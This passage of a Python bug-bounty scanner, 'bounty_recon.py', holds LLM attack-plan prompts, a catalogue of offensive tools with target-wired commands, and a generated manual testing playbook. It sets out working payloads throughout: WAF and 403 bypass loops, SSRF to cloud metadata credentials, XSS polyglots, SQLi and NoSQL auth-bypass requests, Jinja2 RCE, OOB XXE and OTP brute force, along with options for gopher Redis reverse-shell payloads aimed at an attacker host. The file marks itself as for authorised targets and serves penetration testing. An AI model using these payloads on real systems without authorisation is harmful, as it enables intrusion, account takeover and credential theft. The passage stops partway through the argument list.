            # UPHELD: leaves decision CONFIRMED, now cross-model verified
            console.print(f"       [dim]↳ verify ({verify_provider}): {t['verify_verdict']}[/dim]"
                          if HAS_RICH else f"       ↳ verify ({verify_provider}): {t['verify_verdict']}")
        results.append(t)
    return results

def ai_attack_plan(domain: str, findings: list, provider: str, model: str) -> str:
    top = sorted(findings, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4))[:25]
    summary = "\n".join(f"- [{f.get('severity')}] {f.get('title') or f.get('detail','')} ({f.get('url','')})" for f in top)
    return ai_ask(
        f"""Target: {domain}\nRecon findings (top {len(top)}):\n{summary}\n
Produce a prioritised attack plan: top 3 chains to pursue first (with concrete steps + tools),
what to look for in responses, and low/medium/high effort per chain. Under 450 words.""",
        provider, model, "You are a senior penetration tester. Be practical and specific.")


def build_ai_analysis_context(result: "ScanResult", max_endpoints: int = 60,
                              max_params: int = 60, max_findings: int = 40) -> dict:
    """Compact, serialisable snapshot of the WHOLE scan for the deep-analysis AI.

    Pure (no I/O) so it can be unit-tested. Caps list sizes to keep the prompt
    within token budgets.
    """
    tech = {}
    for host, items in (result.technologies or {}).items():
        tech[host] = items[:8] if isinstance(items, list) else items
    findings = [{"severity": f.get("severity"),
                 "title": f.get("title") or f.get("detail") or f.get("header"),
                 "url": f.get("url") or f.get("host")}
                for f in (result.findings or [])][:max_findings]
    return {
        "target": result.target,
        "subdomains": (result.subdomains or [])[:40],
        "live_hosts": [h.get("url") if isinstance(h, dict) else h
                       for h in (result.live_hosts or [])][:40],
        "technologies": tech,
        "waf": result.waf_detected or {},
        "endpoints": (result.endpoints or [])[:max_endpoints],
        "parameters": (result.parameters or [])[:max_params],
        "findings": findings,
        "finding_counts": result.summary or {},
    }


AI_ANALYSIS_SYSTEM = (
    "You are a senior web application penetration tester reviewing the output of an "
    "AUTOMATED, deterministic recon scanner. The scanner only runs fixed checks and "
    "WILL have missed things. Your job is to reason about what a human should look at "
    "next — gaps, untested surfaces and plausible chains — WITHOUT inventing findings. "
    "This is an UNAUTHENTICATED black-box scan. Be concrete and tie every point to the "
    "actual hosts/tech/endpoints shown. Mark anything unproven as 'needs manual check'."
)


def ai_deep_analysis(result: "ScanResult", provider: str, model: str) -> str:
    """Feed the AI the full scan context; get a gap-analysis + final report (markdown)."""
    ctx = build_ai_analysis_context(result)
    prompt = (
        "Here is the full scan context as JSON:\n\n```json\n"
        + json.dumps(ctx, indent=2, ensure_ascii=False)
        + "\n```\n\nWrite a markdown analyst report with these sections:\n"
        "1. **Coverage gaps** — vuln classes / surfaces the automated scan did NOT test "
        "or that need manual review, specific to the tech and endpoints above.\n"
        "2. **Deeper leads** — for each interesting host/endpoint, the concrete manual "
        "tests to run next (name the tool/command).\n"
        "3. **Plausible chains** — how the observed items might combine.\n"
        "4. **Prioritised next actions** — an ordered checklist (most promising first).\n"
        "5. **Analyst verdict** — one short paragraph: what is worth time vs. a dead end.\n"
        "Do not claim vulnerabilities that aren't evidenced. Under 700 words."
    )
    return ai_ask(prompt, provider, model, AI_ANALYSIS_SYSTEM, max_tokens=3000)


# ── Main ──────────────────────────────────────────────────────────────────────
# ══════════════════════════════════════════════════════════════════════════════
#  v5.0 — EXTERNAL TOOL AUDIT + MANUAL-METHODS PLAYBOOK + RED-TEAM MATRIX
# ══════════════════════════════════════════════════════════════════════════════

# (name, category, install hint, target-wired one-liner template)
EXTERNAL_TOOLS = [
    ("subfinder",    "recon",     "go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest",
     "subfinder -d {domain} -all -recursive -silent | tee subs.txt"),
    ("amass",        "recon",     "go install github.com/owasp-amass/amass/v4/...@master",
     "amass enum -passive -d {domain} -o amass.txt"),
    ("dnsx",         "recon",     "go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest",
     "cat subs.txt | dnsx -silent -a -resp -o resolved.txt"),
    ("naabu",        "recon",     "go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest",
     "naabu -list resolved.txt -top-ports 1000 -silent -o ports.txt"),
    ("httpx",        "recon",     "go install github.com/projectdiscovery/httpx/cmd/httpx@latest",
     "cat subs.txt | httpx -silent -title -tech-detect -status-code -o live.txt"),
    ("katana",       "crawl",     "go install github.com/projectdiscovery/katana/cmd/katana@latest",
     "katana -u https://{domain} -jc -kf all -d 5 -silent -o crawl.txt"),
    ("gau",          "crawl",     "go install github.com/lc/gau/v2/cmd/gau@latest",
     "gau {domain} --subs | tee gau.txt"),
    ("waybackurls",  "crawl",     "go install github.com/tomnomnom/waybackurls@latest",
     "waybackurls {domain} | tee wayback.txt"),
    ("gf",           "triage",    "go install github.com/tomnomnom/gf@latest  (+ copy gf patterns to ~/.gf)",
     "cat gau.txt wayback.txt | gf xss | tee xss_params.txt   # also: ssrf sqli idor redirect lfi ssti"),
    ("ffuf",         "content",   "go install github.com/ffuf/ffuf/v2@latest",
     "ffuf -w ~/wordlists/common.txt -u https://{domain}/FUZZ -mc all -fc 404 -ac -o ffuf.json"),
    ("feroxbuster",  "content",   "brew install feroxbuster",
     "feroxbuster -u https://{domain} -w ~/wordlists/common.txt -x php,json,bak -C 404"),
    ("arjun",        "params",    "pipx install arjun",
     "arjun -u https://{domain}/api/ -m GET,POST -oT arjun.txt"),
    ("paramspider",  "params",    "pipx install paramspider",
     "paramspider -d {domain}"),
    ("nuclei",       "scan",      "go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest",
     "nuclei -u https://{domain} -severity low,medium,high,critical -o nuclei.txt"),
    ("cvemap",       "scan",      "go install github.com/projectdiscovery/cvemap/cmd/cvemap@latest",
     "cvemap -product nginx,jenkins -severity high,critical -kev -j   # map detected tech → CVE DB (--cvemap)"),
    ("dalfox",       "xss",       "go install github.com/hahwul/dalfox/v2@latest",
     "cat xss_params.txt | dalfox pipe --skip-bav --waf-evasion -o dalfox.txt"),
    ("kxss",         "xss",       "go install github.com/Emoe/kxss@latest",
     "cat urls.txt | kxss   # which chars reflect UNencoded (cheap reflection stage)"),
    ("Gxss",         "xss",       "go install github.com/KathanP19/Gxss@latest",
     "cat urls.txt | Gxss -c 50 -o reflected.txt   # reflection detection at scale"),
    ("XSStrike",     "xss",       "git clone https://github.com/s0md3v/XSStrike && pip install -r XSStrike/requirements.txt",
     "python3 XSStrike.py -u 'https://{domain}/?q=1'   # context-aware payload fuzzing"),
    ("sqlmap",       "sqli",      "pipx install sqlmap  (or apt/brew)",
     "sqlmap -u 'https://{domain}/?id=1' --batch --risk 3 --level 5 --random-agent --tamper=space2comment"),
    ("ghauri",       "sqli",      "pipx install ghauri",
     "ghauri -u 'https://{domain}/?id=1' --batch --dbs"),
    # NoSQLMap (Python-2, abandoned) retired → native NoSQLi in deep_nosqli_param()
    # + Payloads/nosqli.txt. Gopherus (Python-2) retired → native make_gopher_payload()
    # (run: bounty_recon.py --gopher redis-rev ...). SSRFmap stays for binary fastcgi/mysql.
    ("SSRFmap",      "ssrf",      "git clone https://github.com/swisskyrepo/SSRFmap && python3 -m pip install -r SSRFmap/requirements.txt --break-system-packages",
     "python3 SSRFmap/ssrfmap.py -r request.txt -p url -m readfiles,portscan,aws,fastcgi   # SSRF automation"),
    ("SSTImap",      "ssti",      "git clone https://github.com/vladko312/SSTImap && python3 -m pip install -r SSTImap/requirements.txt --break-system-packages",
     "python3 sstimap.py -u 'https://{domain}/?name=John'   # detect + exploit SSTI (tplmap successor)"),
    ("tplmap",       "ssti",      "git clone https://github.com/epinna/tplmap && python3 -m pip install -r tplmap/requirements.txt --break-system-packages",
     "python3 tplmap.py -u 'https://{domain}/?q=1'   # classic SSTI engine detection/exploit"),
    ("commix",       "cmdi",      "git clone https://github.com/commixproject/commix  (or pipx install commix)",
     "python3 commix.py -u 'https://{domain}/?q=1' --batch   # automated OS command-injection detect/exploit"),
    ("lfimap",       "lfi",       "git clone https://github.com/hansmach1ne/lfimap && python3 -m pip install -r lfimap/requirements.txt --break-system-packages",
     "python3 lfimap.py -U 'https://{domain}/?file=index' -a   # LFI/RFI + PHP wrappers + log poison"),
    ("interactsh-client", "oob",  "go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest",
     "interactsh-client -v    # use the generated OOB domain in blind SQLi/SSRF/XXE/RCE/SSTI"),
    ("trufflehog",   "secrets",   "brew install trufflehog",
     "trufflehog github --org={org} --only-verified"),
    ("wscat",        "websocket", "npm i -g wscat",
     'wscat -c "wss://{domain}/ws" -H "Origin: https://evil.com"   # CSWSH origin test'),
]


# Standard install dirs for offensive CLIs that often aren't on a subprocess PATH
# (Go tools land in $GOPATH/bin / ~/go/bin; pipx in ~/.local/bin; brew in its prefix).
def _tool_search_dirs():
    dirs = []
    home = os.path.expanduser("~")
    gobin = os.environ.get("GOBIN") or os.path.join(os.environ.get("GOPATH", os.path.join(home, "go")), "bin")
    dirs += [gobin, os.path.join(home, "go", "bin"), os.path.join(home, ".local", "bin"),
             "/opt/homebrew/bin", "/usr/local/bin", "/usr/local/go/bin",
             os.path.join(home, ".cargo", "bin")]
    # de-dupe, keep existing only
    seen, out = set(), []
    for d in dirs:
        if d and d not in seen and os.path.isdir(d):
            seen.add(d); out.append(d)
    return out


def tool_path(name: str):
    """Resolve a CLI like shutil.which, but ALSO look in the standard tool dirs
    (~/go/bin, ~/.local/bin, brew, cargo) so a short subprocess PATH doesn't
    report installed tools as missing."""
    p = shutil.which(name)
    if p:
        return p
    for d in _tool_search_dirs():
        cand = os.path.join(d, name)
        if os.path.isfile(cand) and os.access(cand, os.X_OK):
            return cand
    return None


# Clone-based tools: name -> entry script inside the cloned repo dir. These run as
# `python3 <dir>/<entry>.py`, not as a PATH binary, so they're resolved by locating
# the checkout (clone_tool_path) rather than shutil.which.
CLONE_TOOLS = {
    "SSRFmap":  "ssrfmap.py",
    "SSTImap":  "sstimap.py",
    "tplmap":   "tplmap.py",
    "commix":   "commix.py",
    "lfimap":   "lfimap/lfimap.py",   # nested entry inside the lfimap checkout
}


def _clone_search_bases():
    """Common places a tool checkout might live, repo dir first."""
    home = os.path.expanduser("~")
    bases = [os.path.dirname(os.path.abspath(__file__)), os.getcwd(), home,
             os.path.join(home, "tools"), os.path.join(home, "opt"),
             os.path.join(home, "src"), os.path.join(home, "go", "src"),
             "/opt", "/usr/local/src"]
    seen, out = set(), []
    for b in bases:
        if b and b not in seen and os.path.isdir(b):
            seen.add(b); out.append(b)
    return out


def clone_tool_path(name: str):
    """Find a git-clone tool's entry script (e.g. SSRFmap/ssrfmap.py) in the common
    checkout locations (case-insensitive dir match). Returns the script path or None."""
    entry = CLONE_TOOLS.get(name)
    if not entry:
        return None
    for base in _clone_search_bases():
        cand = os.path.join(base, name, entry)
        if os.path.isfile(cand):
            return cand
        try:
            for d in os.listdir(base):
                if d.lower() == name.lower():
                    c2 = os.path.join(base, d, entry)
                    if os.path.isfile(c2):
                        return c2
        except Exception:
            pass
    return None


def check_external_tools(domain: str, org: str = "") -> list:
    """Report which offensive CLIs are installed + target-wired one-liners.
    PATH binaries are resolved via tool_path(); git-clone tools via clone_tool_path()
    so a present checkout counts as installed (and shows its real run command)."""
    rows = []
    for name, cat, install, oneliner in EXTERNAL_TOOLS:
        is_clone = name in CLONE_TOOLS
        if is_clone:
            cpath = clone_tool_path(name)
            installed = bool(cpath)
            path = cpath or ""
        else:
            path = tool_path(name)
            installed = bool(path)
        try:
            cmd = oneliner.format(domain=domain, org=org or domain.split(".")[0])
        except Exception:
            cmd = oneliner
        if is_clone and path:
            # rewrite to the real checkout path so the one-liner is runnable as-is
            cmd = re.sub(r'python[23]?\s+\S*?' + re.escape(CLONE_TOOLS[name]),
                         f"python3 {path}", cmd)
            if path not in cmd:
                cmd = f"python3 {path}   # {cmd}"
        # clone tools stay in the "optional" bucket when NOT found, so a missing
        # checkout never shows as a scary "missing core tool".
        optional = is_clone and not installed
        rows.append({"tool": name, "category": cat, "installed": installed,
                     "path": path or "", "install": install, "oneliner": cmd,
                     "optional": optional})
    return rows


def print_tool_audit(rows: list):
    present = [r for r in rows if r["installed"]]
    missing = [r for r in rows if not r["installed"] and not r.get("optional")]
    optional = [r for r in rows if not r["installed"] and r.get("optional")]
    if HAS_RICH:
        head = (f"\n[bold]External tool audit[/bold] — "
                f"[green]{len(present)} installed[/green], [yellow]{len(missing)} missing[/yellow]")
        if optional:
            head += f", [dim]{len(optional)} optional not installed[/dim]"
        console.print(head)
        for r in present:
            console.print(f"  [green]✓[/green] {r['tool']:<18} [dim]{r['category']}[/dim]")
        for r in missing:
            console.print(f"  [yellow]✗[/yellow] {r['tool']:<18} [dim]{r['install']}[/dim]")
        for r in optional:
            console.print(f"  [dim]○ {r['tool']:<18} optional ({r['category']}) — {r['install']}[/dim]")
    else:
        print(f"\nExternal tools: {len(present)} installed, {len(missing)} missing, "
              f"{len(optional)} optional not installed")
        for r in present: print(f"  ✓ {r['tool']} ({r['category']})")
        for r in missing: print(f"  ✗ {r['tool']} — install: {r['install']}")
        for r in optional: print(f"  ○ {r['tool']} (optional, {r['category']}) — {r['install']}")


# Red-team chaining matrix: a lone finding that is "nothing" becomes reportable
# only when chained. Keep standalone noise OUT of reports; build the chain first.
# ══════════════════════════════════════════════════════════════════════════════
# v5.4 — AUTO-CHAINING ENGINE (machine-readable exploit chains)
# Reads exploit_chains/chains.json and fires a chain when the finding categories it
# needs are all present in this scan → an "Attack Chains" report section. A chain
# entry supports "requires" (ALL categories present) and/or "requires_any" (ANY).
# ══════════════════════════════════════════════════════════════════════════════
_ATTACK_CHAINS_CACHE = {"data": None}


def load_attack_chains():
    """Load chains.json from the repo (cached). Falls back to a built-in minimal
    set if the file is missing/corrupt so the engine never hard-fails."""
    if _ATTACK_CHAINS_CACHE["data"] is not None:
        return _ATTACK_CHAINS_CACHE["data"]
    data = []
    try:
        p = Path(__file__).resolve().parent / "exploit_chains" / "chains.json"
        data = json.loads(p.read_text(encoding="utf-8"))
        if not isinstance(data, list):
            data = []
    except Exception:
        data = [
            {"id": "ssrf-cloud-rce", "name": "SSRF → Cloud Metadata → RCE",
             "severity": "Critical", "requires": ["ssrf"],
             "impact": "SSRF reaches cloud metadata → IAM creds → account pivot.",
             "steps": ["Confirm SSRF OOB.", "Hit 169.254.169.254.", "Use stolen creds."]},
        ]
    _ATTACK_CHAINS_CACHE["data"] = data
    return data


def build_attack_chains(findings):
    """Return the chains whose prerequisites are satisfied by the current findings,
    highest-severity first, each annotated with the categories that triggered it."""
    cats = {f.get("category", "") for f in (findings or [])}
    out = []
    for ch in load_attack_chains():
        req = set(ch.get("requires", []) or [])
        req_any = set(ch.get("requires_any", []) or [])
        if not req and not req_any:
            continue
        if req and not req.issubset(cats):
            continue
        if req_any and not (req_any & cats):
            continue
        matched = sorted((req | (req_any & cats)) & cats)
        out.append({**ch, "matched_on": matched})
    out.sort(key=lambda c: SEV_ORDER.get(c.get("severity", "Info"), 9))
    return out


REDTEAM_CHAINS = [
    ("Open redirect",         "+ OAuth code theft via redirect_uri",         "ATO (Critical)"),
    ("Subdomain takeover",    "+ OAuth redirect_uri registered on it",       "ATO (Critical)"),
    ("SSRF (DNS-only)",       "+ internal svc access + data retrieval (IMDS)","Creds/RCE (Crit)"),
    ("Host header injection", "+ password-reset email uses the host",        "ATO (High)"),
    ("CORS wildcard+creds",   "+ credentialed request exfils user data",     "High"),
    ("CSRF",                  "+ sensitive action (email/funds change)",     "High"),
    ("Rate-limit bypass",     "+ OTP/token brute succeeds",                  "ATO (High)"),
    ("403/ACL bypass",        "+ admin function reached behind it",          "High/Critical"),
    ("Self-XSS",              "+ CSRF/login-CSRF to trigger on victim",      "Medium"),
    ("GraphQL introspection", "+ auth-bypass mutation or IDOR on node()",    "High"),
    ("S3 listing",            "+ JS bundle API keys / OAuth secrets",        "High"),
]


def _manual_md(result: "ScanResult", domain: str, base_url: str, scan_urls: list,
               tool_rows: list) -> str:
    """Build the per-target MANUAL testing playbook (markdown)."""
    params = (result.parameters or [])[:25]
    sample_p = params[0] if params else "id"
    eps = (result.endpoints or [])[:15]
    forbidden = [f["url"] for f in result.findings
                 if f.get("category") == "access-bypass"][:10]
    waf_lines = []
    for host, w in (result.waf_detected or {}).items():
        if w.get("vendor"):
            waf_lines.append(f"- **{host}** → {w['vendor']} ({w.get('confidence')})")
            for t in w.get("bypass_tips", [])[:6]:
                waf_lines.append(f"    - {t}")
    waf_block = "\n".join(waf_lines) or "- No WAF fingerprinted (or --waf not run)."

    present = [r["tool"] for r in tool_rows if r["installed"]]
    pipe = "\n".join(f"{r['oneliner']}" for r in tool_rows
                     if r["category"] in ("recon", "crawl", "triage", "content"))

    ep_list = "\n".join(f"- `{e}`" for e in eps) or "- (run with --wayback --param-mine --js to populate)"
    param_list = ", ".join(f"`{p}`" for p in params) or "(none mined yet)"
    chain_rows = "\n".join(f"| {a} | {b} | {c} |" for a, b, c in REDTEAM_CHAINS)

    return f"""# Manual Testing Playbook — {domain}

> Generated by bounty_recon.py v{VERSION}. **Authorised targets only.**
> The scanner automates the obvious; THIS file is the by-hand checklist for the
> leads it can only point at. **Much of it now runs automatically** — re-run with
> `--auto-manual` (and `--auth-a/--auth-b` for the account-bound IDOR/MFA/reset
> probes) to execute the bypass walk, reflection/CORS/redirect/SSTI and blind OOB
> probes across the whole surface, auto-confirmed. What remains below is what still
> needs a human: judgement calls, multi-step chains, and anything account-specific.
> Proxy everything through Burp/Caddy and confirm by
> hand before reporting. Marker discipline: use a unique random string (not a
> generic word) so reflection is unambiguous:
> ```bash
> m=$(head -c 12 /dev/urandom | base64 | tr -d '+/=' | head -c 12)
> curl -s "{base_url}/search?q=$m" | grep -c "$m"   # reflection iff > 0
> ```

Base URL: `{base_url}`  |  Live hosts: {len(result.live_hosts or [])}  |  Mined params: {len(result.parameters or [])}

---

## 0. Recon → content → triage pipeline (installed: {', '.join(present) or 'none — see --tools'})
```bash
{pipe}
```

## 1. WAF / 403 bypass — the "403→302" hunt (manual)
Detected WAF:
{waf_block}

When a path/endpoint returns **403/401**, a mutated request that returns **302/301/307/405/500** means a *different, often less-protected code path* was reached. Walk the matrix in order — stop at the first status/body change, then confirm in Burp:

```bash
U="{forbidden[0] if forbidden else base_url + '/admin'}"
# 1) path normalisation (edge-vs-origin parser differential)
for p in '/%2e/' '/.' '//' '/;/' '/..;/' '%2f' '/%252e/' '..%2f' ; do
  curl -sk -o /dev/null -w "$p -> %{{http_code}}\\n" "$U$p"; done
# 2) trailing chars
for s in '/' '//' '/.' '?' '#' '%20' '%09' '.json' ; do
  curl -sk -o /dev/null -w "$s -> %{{http_code}}\\n" "$U$s"; done
# 3) trusted-proxy headers (single + combos)
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Original-URL: /' 'X-Rewrite-URL: /' \\
         'True-Client-IP: 127.0.0.1' 'X-Forwarded-Host: localhost' \\
         'Forwarded: for=127.0.0.1;host=localhost;proto=http' ; do
  curl -sk -o /dev/null -w "[$h] -> %{{http_code}}\\n" -H "$h" "$U"; done
# 4) method tampering (ACL often guards GET only)
for m in POST PUT PATCH DELETE OPTIONS TRACE FOO ; do
  curl -sk -o /dev/null -w "$m -> %{{http_code}}\\n" -X "$m" "$U"; done
# 5) ffuf the whole matrix at once
ffuf -w bypass-headers.txt:H -u "$U" -mc all   # -H "FUZZ"
```
WAF-evasion payload order (arsenal): **encoding → parser-quirk → protocol → vendor rule**. Most wins land at parser-quirk because the WAF and origin disagree on what a valid request is.

## 2. Discovered endpoints to test by hand
{ep_list}

Mined parameters: {param_list}

## 3. Per-class manual recipes (sample param `{sample_p}`)

### IDOR / BOLA  (highest $ / effort)
```bash
# numeric / UUID swap between two of YOUR OWN test accounts (A, B)
curl -sk "{base_url}/api/user/1001/profile" -H "Authorization: Bearer $A"   # your id
curl -sk "{base_url}/api/user/1002/profile" -H "Authorization: Bearer $A"   # victim id → leak?
# method swap, old api version, add param
curl -sk -X PUT "{base_url}/api/user/1002" -H "Authorization: Bearer $A"
curl -sk "{base_url}/v1/users/1002"   # vs protected /v2/
curl -sk "{base_url}/api/orders?user_id=1002" -H "Authorization: Bearer $A"
```

### SSRF  (param `url`,`next`,`dest`,`image`,`callback`,`webhook`)
```bash
OOB=yourid.oast.pro   # interactsh / Collaborator
curl -sk "{base_url}/fetch?url=http://$OOB/"                 # confirm egress
curl -sk "{base_url}/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# allow-list bypass: http://127.1  http://2130706433  http://[::1]  http://evil.com@127.0.0.1
# gopher → redis/memcached: gopher://127.0.0.1:6379/_  ; redirect chain if filter only checks 1st URL
```

### XSS  (reflected/stored/DOM)
```bash
# reflect test with marker, then escalate context
curl -sk "{base_url}/?{sample_p}=xss${{RANDOM}}svg/onload=alert(1)"
# polyglot (HTML/JS/attr):
'">><marquee><img src=x onerror=confirm(1)></marquee>
# DOM sinks: location.hash/search/name → innerHTML/eval/document.write  (grep the JS)
# automate the reflected set: cat xss_params.txt | dalfox pipe --waf-evasion
```

### SQLi / NoSQLi
```bash
# error+boolean+time, MySQL/PG/MSSQL
curl -sk "{base_url}/?{sample_p}=1'"         ; curl -sk "{base_url}/?{sample_p}=1' AND SLEEP(5)-- -"
sqlmap -u "{base_url}/?{sample_p}=1" --batch --level 5 --risk 3 --random-agent --tamper=space2comment,between
# NoSQL auth bypass (JSON body):
curl -sk -X POST "{base_url}/api/login" -H 'Content-Type: application/json' \\
  -d '{{"username":{{"$ne":null}},"password":{{"$ne":null}}}}'
```

### SSTI
```bash
# send each; a 49 / 7777777 in the response = engine hit
for p in '{{{{7*7}}}}' '${{7*7}}' '<%= 7*7 %>' '#{{7*7}}' '{{{{7*"7"}}}}' ; do
  curl -sk "{base_url}/?{sample_p}=$p"; echo; done
# Jinja2 RCE: {{{{config.__class__.__init__.__globals__['os'].popen('id').read()}}}}
```

### XXE / file-upload / open-redirect / CORS / JWT / GraphQL
```bash
# XXE: POST an XML body with <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://$OOB/">]> — OOB confirms
# Upload: swap Content-Type, double ext (x.php.jpg), magic bytes, SVG with <image href=file:///etc/passwd>
# Open redirect: {base_url}/login?next=//evil.com  (then chain to OAuth redirect_uri for ATO)
# CORS:  curl -sk -H "Origin: https://evil.com" -I "{base_url}/api/me"  → look for ACAO reflect + ACAC:true
# JWT:   alg:none, HS/RS key confusion, kid path traversal; hashcat -m 16500 jwt rockyou.txt
# GraphQL: POST {{"query":"{{__schema{{types{{name fields{{name}}}}}}}}"}} → map mutations → IDOR on node()
```

### Auth / MFA / rate-limit (your own test accounts)
```bash
# OTP brute (no rate limit): ffuf -w <(seq -w 000000 999999) -u {base_url}/api/verify-otp -X POST \\
#   -H 'Content-Type: application/json' -d '{{"otp":"FUZZ"}}' -fc 400,429 -t 5
# MFA workflow skip: after user+pass, go straight to /dashboard skipping /mfa/verify
# password-reset: host-header injection → token in attacker-controlled link; token reuse/no-expiry
```

---

## 4. Red-team chaining matrix (don't report the left column alone — build the chain)
| Standalone (≈ nothing) | Chain with | Result |
|---|---|---|
{chain_rows}

## 5. OOB-or-it-didn't-happen
Every **blind** primitive (SQLi/SSRF/XXE/RCE/XSS) needs an out-of-band callback
(interactsh / Burp Collaborator) before you believe it. A SQL-error string in a
500 page is not proof — a callback is.

## 6. Never submit alone (kills your validity ratio)
Missing security headers · missing SPF/DKIM/DMARC · GraphQL introspection alone ·
version banners w/o working CVE · clickjacking on non-sensitive pages · CORS `*`
w/o creds exfil · logout/login CSRF · self-XSS · open-redirect w/o ATO chain ·
rate-limit on non-critical forms · internal IP in error · weak ciphers · missing
cookie flags alone.
"""


def generate_manual_playbook(result: "ScanResult", domain: str, base_url: str,
                             scan_urls: list, tool_rows: list, out_path: Path):
    out_path.write_text(_manual_md(result, domain, base_url, scan_urls, tool_rows),
                        encoding="utf-8")


def main():
    global OOB_SESSION
    ap = argparse.ArgumentParser(
        description=f"bounty_recon.py v{VERSION} — Bug Bounty Passive Recon & Misconfiguration Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    ap.add_argument("-t","--target",          default=None, help="Target domain (e.g. example.com). Required unless using --gopher.")
    ap.add_argument("--url",                  help="Override base URL for scanning")
    ap.add_argument("--cors-origin",          action="append", default=[], dest="cors_origins")
    ap.add_argument("--nuclei",               action="store_true", help="Run nuclei")
    ap.add_argument("--js",                   action="store_true", help="Scan JS files for secrets & endpoints")
    ap.add_argument("--playwright",           action="store_true", help="Headless Playwright crawl")
    ap.add_argument("--s3",                   action="store_true", help="Check S3/GCS bucket permutations")
    ap.add_argument("--graphql",              action="store_true", help="Run GraphQL full audit")
    ap.add_argument("--waf",                  action="store_true", help="Fingerprint WAF vendor")
    ap.add_argument("--ssrf",                 action="store_true", help="Detect SSRF parameter names")
    ap.add_argument("--ssrf-callback",        default="", dest="ssrf_callback", help="OOB callback URL for active SSRF probe")
    ap.add_argument("--open-redirect",        action="store_true", dest="open_redirect", help="Detect open redirect params")
    ap.add_argument("--ssti",                 action="store_true", help="SSTI canary injection test")
    ap.add_argument("--proto-pollution",      action="store_true", dest="proto_pollution", help="Prototype pollution detection")
    ap.add_argument("--race",                 action="store_true", help="Race condition endpoint hints")
    ap.add_argument("--idor",                 action="store_true", help="IDOR candidate detection")
    ap.add_argument("--lfi-xxe",              action="store_true", dest="lfi_xxe", help="LFI/XXE surface detection")
    ap.add_argument("--wayback",              action="store_true", help="Fetch Wayback Machine parameterised URLs")
    ap.add_argument("--param-mine",           action="store_true", dest="param_mine", help="Mine unique parameter names from all discovered URLs")
    ap.add_argument("--idn",                  action="store_true", help="Check IDN homoglyph domains")
    ap.add_argument("--cve",                  action="store_true", help="CVE fingerprint detection (version-verified; CISA KEV cross-checked)")
    ap.add_argument("--no-kev",               action="store_true", dest="no_kev",
                    help="Skip the CISA KEV catalogue lookup during --cve (offline / no KEV annotation)")
    ap.add_argument("--ports",                default="", dest="ports",
                    help="In-process TCP connect scan per live host: top100 | top1000 | a CSV like 22,80,443,8080")
    ap.add_argument("--cvemap",               action="store_true", dest="cvemap",
                    help="Enrich findings via the external `cvemap` CLI (if installed), keyed to detected product+version")
    ap.add_argument("--gopher",               default="", dest="gopher",
                    help="Generate a gopher:// SSRF→backend payload and exit (native Gopherus replacement): "
                         "redis | redis-rev | memcached | smtp | zabbix (fastcgi/mysql → use SSRFmap)")
    ap.add_argument("--gopher-host",          default="127.0.0.1", dest="gopher_host", help="gopher target host (default 127.0.0.1)")
    ap.add_argument("--gopher-port",          default=None, type=int, dest="gopher_port", help="gopher target port (defaults per service)")
    ap.add_argument("--gopher-rhost",         default="ATTACKER", dest="gopher_rhost", help="reverse-shell/listener host for redis-rev/smtp")
    ap.add_argument("--gopher-rport",         default="4444", dest="gopher_rport", help="reverse-shell listener port (default 4444)")
    ap.add_argument("--gopher-cmd",           default="id", dest="gopher_cmd", help="command for redis/zabbix cron/exec payloads (default: id)")
    ap.add_argument("--cache-poison",         action="store_true", dest="cache_poison", help="Host-override cache-poisoning probe")
    ap.add_argument("--lib-versions",         action="store_true", dest="lib_versions", help="Detect outdated JS libraries (retire.js-lite)")
    ap.add_argument("--xss",                  action="store_true",
                    help="Reflected-XSS surface: canary + metachar reflection matrix (HTTP-only lead)")
    ap.add_argument("--access-bypass",        action="store_true", dest="access_bypass",
                    help="On 401/403 endpoints, try path-normalisation (dot-encoding / ..;) + X-Forwarded-* spoofs for a 200")
    ap.add_argument("--tls-downgrade",        action="store_true", dest="tls_downgrade",
                    help="Flag https endpoints that 3xx-redirect to cleartext http://")
    ap.add_argument("--content",              action="store_true",
                    help="Brute-force hidden folders/files per host (content discovery) + scan found files for secrets")
    ap.add_argument("--max-hosts",            type=int, default=25, dest="max_hosts",
                    help="Scan up to N live subdomains with the per-host modules (default 25; raise to cover every host)")
    ap.add_argument("--all-hosts",            action="store_true", dest="all_hosts",
                    help="Scan EVERY live subdomain (overrides --max-hosts)")
    ap.add_argument("--deep",                 action="store_true",
                    help="DEEP active injection across ALL discovered params: SQLi (error/boolean/time), "
                         "cmdi, NoSQLi, LFI, open-redirect, SSRF, XSS, SSTI. Time/cmdi/OOB probes need --active.")
    ap.add_argument("--oob",                  default="", dest="oob",
                    help="OOB callback host (interactsh/Collaborator) for blind SSRF/cmdi; defaults to --ssrf-callback")
    ap.add_argument("--no-oob-auto",          action="store_true", dest="no_oob_auto",
                    help="Disable the auto-spawned managed interactsh session (blind SSRF/RCE then stay UNCONFIRMED)")
    ap.add_argument("--cve-feed",             action="store_true", dest="cve_feed",
                    help="Query the live NVD CVE feed for each detected technology (fresh CVE leads)")
    ap.add_argument("--update-templates",     action="store_true", dest="update_templates",
                    help="Run `nuclei -update-templates` before scanning (grab the newest CVE templates)")
    ap.add_argument("--manual",               action="store_true",
                    help="Write a per-target MANUAL testing playbook (one-liners, bypass matrix, chaining)")
    ap.add_argument("--auto-manual",          action="store_true", dest="auto_manual",
                    help="EXECUTE the manual playbook (not just print it): bypass walk + reflection/CORS/"
                         "redirect/SSTI + blind OOB probes across the whole discovered surface, auto-confirmed")
    ap.add_argument("--auth-a",               default="", dest="auth_a",
                    help="Account-A credential for auth-bound probes (bearer token, 'Cookie: …', or 'Header: val')")
    ap.add_argument("--auth-b",               default="", dest="auth_b",
                    help="Account-B credential (second test account) — enables cross-account IDOR/BOLA proof")
    ap.add_argument("--auth-a-pre-mfa",       default="", dest="auth_a_pre_mfa",
                    help="A session token captured AFTER password but BEFORE 2FA — enables MFA/step-up skip proof")
    ap.add_argument("--reset-email",          default="", dest="reset_email",
                    help="Your test-inbox address — enables OOB-confirmed password-reset host-header injection")
    ap.add_argument("--creds-a",              default="", dest="creds_a",
                    help="Account-A 'user:pass' — the tool LOGS IN and captures the session for you (no token pasting)")
    ap.add_argument("--creds-b",              default="", dest="creds_b",
